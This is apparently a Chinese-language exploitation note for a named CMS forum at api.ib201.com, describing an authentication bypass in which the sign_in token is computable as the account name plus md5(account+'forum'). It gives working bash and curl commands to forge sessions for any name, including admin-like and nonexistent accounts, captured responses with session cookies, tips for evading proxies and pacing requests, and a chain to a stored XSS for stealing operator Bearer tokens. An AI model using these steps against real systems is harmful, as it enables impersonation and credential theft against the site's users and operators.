# ir201 / ib201 CMS 论坛 sign_in 无口令身份伪造

关联：id=973（同 CMS 的 postContent 存储型 XSS，其 usage 第 1 步即本绕过）。本条只讲认证绕过本身与作用域边界。

## 结论

- 端点：`GET /cms/opi/forum/sign_in?token=<account>/<md5(account+"forum")>`
- 校验项只有一条：token 后半段 == md5(account 段 + 固定盐 `forum`)
- 不校验口令、**不校验账号是否存在**
- 任何字符串作为 account 都能换到 `code=0` + `data==account` + 两个 24h Cookie
- 身份作用域：仅 CMS 论坛命名空间（`/cms/**`），不是全站/运营后台会话

## 0. 前置

- 能直连 CMS 域（本例 `https://api.ib201.com`），无需账号 / 口令 / JWT / 注册
- 执行机挂了系统代理或代理池时必须 `--noproxy '*'`（Python：`trust_env=False`），否则代理返回的 200 会造成假命中
- 建议每请求间隔 ≥3s

## 1. 令牌派生（纯客户端可算）

```
token = <account> + "/" + md5(<account> + "forum")
```

`"forum"` 是硬编码固定盐，前端/服务端都不含任何服务端密钥。

```bash
ACCT='kiki'
printf '%s' "${ACCT}forum" | md5sum
# 64fde496f1c533b150c4eb2ba9b971b0

TOKEN="${ACCT}/$(printf '%s' "${ACCT}forum" | md5sum | cut -d' ' -f1)"
echo "$TOKEN"
# kiki/64fde496f1c533b150c4eb2ba9b971b0
```

注意：`printf '%s'` 而不是 `echo`，避免把换行算进 md5。

## 2. 换会话

```bash
curl -sk --noproxy '*' -i -c jar.txt \
  "https://api.ib201.com/cms/opi/forum/sign_in?token=${TOKEN}"
```

成立回显（实测）：

```
HTTP/2 200
content-length: 64
set-cookie: FORUM_MEMBER_ACCOUNT=kiki; path=/; Max-Age=86400
set-cookie: FORUM_SESSIONID=vWIBe6HxGZ8v; path=/; Max-Age=86400

{"code":0,"message":"操作成功","data":"kiki","succeed":true}
```

判据：`data` 等于你填的 account，且响应头出现 `FORUM_SESSIONID` + `FORUM_MEMBER_ACCOUNT`。

## 3. 关键性质一：不存在的账号也一样成功

```
GET /cms/opi/forum/sign_in?token=zz_nonexist_18712/5c3ad659444e57b3d055ab3fe758a1a7
```

```
HTTP/2 200, 77B
set-cookie: FORUM_MEMBER_ACCOUNT=zz_nonexist_18712; path=/; Max-Age=86400
set-cookie: FORUM_SESSIONID=4s2ESzbCZmPy; path=/; Max-Age=86400

{"code":0,"message":"操作成功","data":"zz_nonexist_18712","succeed":true}
```

→ 服务端不做账号存在性查询，CMS 论坛身份按“任意字符串”成立。
实测同批通过的账号名还包括运营类名字（admin / root / operator / administrator）与多名真实运营昵称，全部 `data==账号名`。

## 4. 关键性质二：negative 对照（唯一校验项是 md5 格式）

```
GET /cms/opi/forum/sign_in?token=kiki/00000000000000000000000000000000
```

```
HTTP/2 200, 60B
（无 Set-Cookie）

{"code":0,"message":"操作成功","data":"","succeed":true}
```

→ `code:0` 只代表接口执行成功；`data` 为空且不下发 Cookie 才是“令牌不对”的信号。
因此本漏洞不是“无校验”，而是“校验材料完全公开可算”。

## 5. 会话能力与作用域边界（实测边界）

能做的：
- 论坛全部写端点（`post/publish`、`comment`、`like`、`collect`）请求体不含账号字段，身份由 `FORUM_SESSIONID` 决定 → 以任意账号名发帖/发评/点赞/收藏。
- 配合 id=973：`postContent` 零转义落库 → 公开帖页 `/cms/post/{id}.html` 原样输出 → 运营台审核预览 `innerHTML` 渲染 → 可窃运营 Bearer。链路起点即本条（无需注册，连“一个自注册账号”都省了）。

做不到的（已实测的边界，别再投入）：
- 同一 Cookie 访问 ubsite `/api/admin/*`、`api.ib201.com /api/user/info` → 恒 86B `{"code":401}`。
- CMS 侧未发现独立的运营/管理命名空间：本会话不是后台会话，不要把它当成“后台权限”。

## 6. 失败排查

| 现象 | 原因 |
|---|---|
| 200 但页面是代理/网关页 | 忘加 `--noproxy '*'` / `trust_env=False` |
| `data:""` 且无 Set-Cookie | md5 段算错；检查拼接无分隔符、大小写、不要带换行 |
| 有 Cookie 但写端点 `data:false` | Cookie 未带（缺 `-b jar.txt`）、SID 过期（86400s）、版块 `modelCode` 不对 |
| 打 `/api/admin/*` 回 401 | 作用域边界如此，非利用失败 |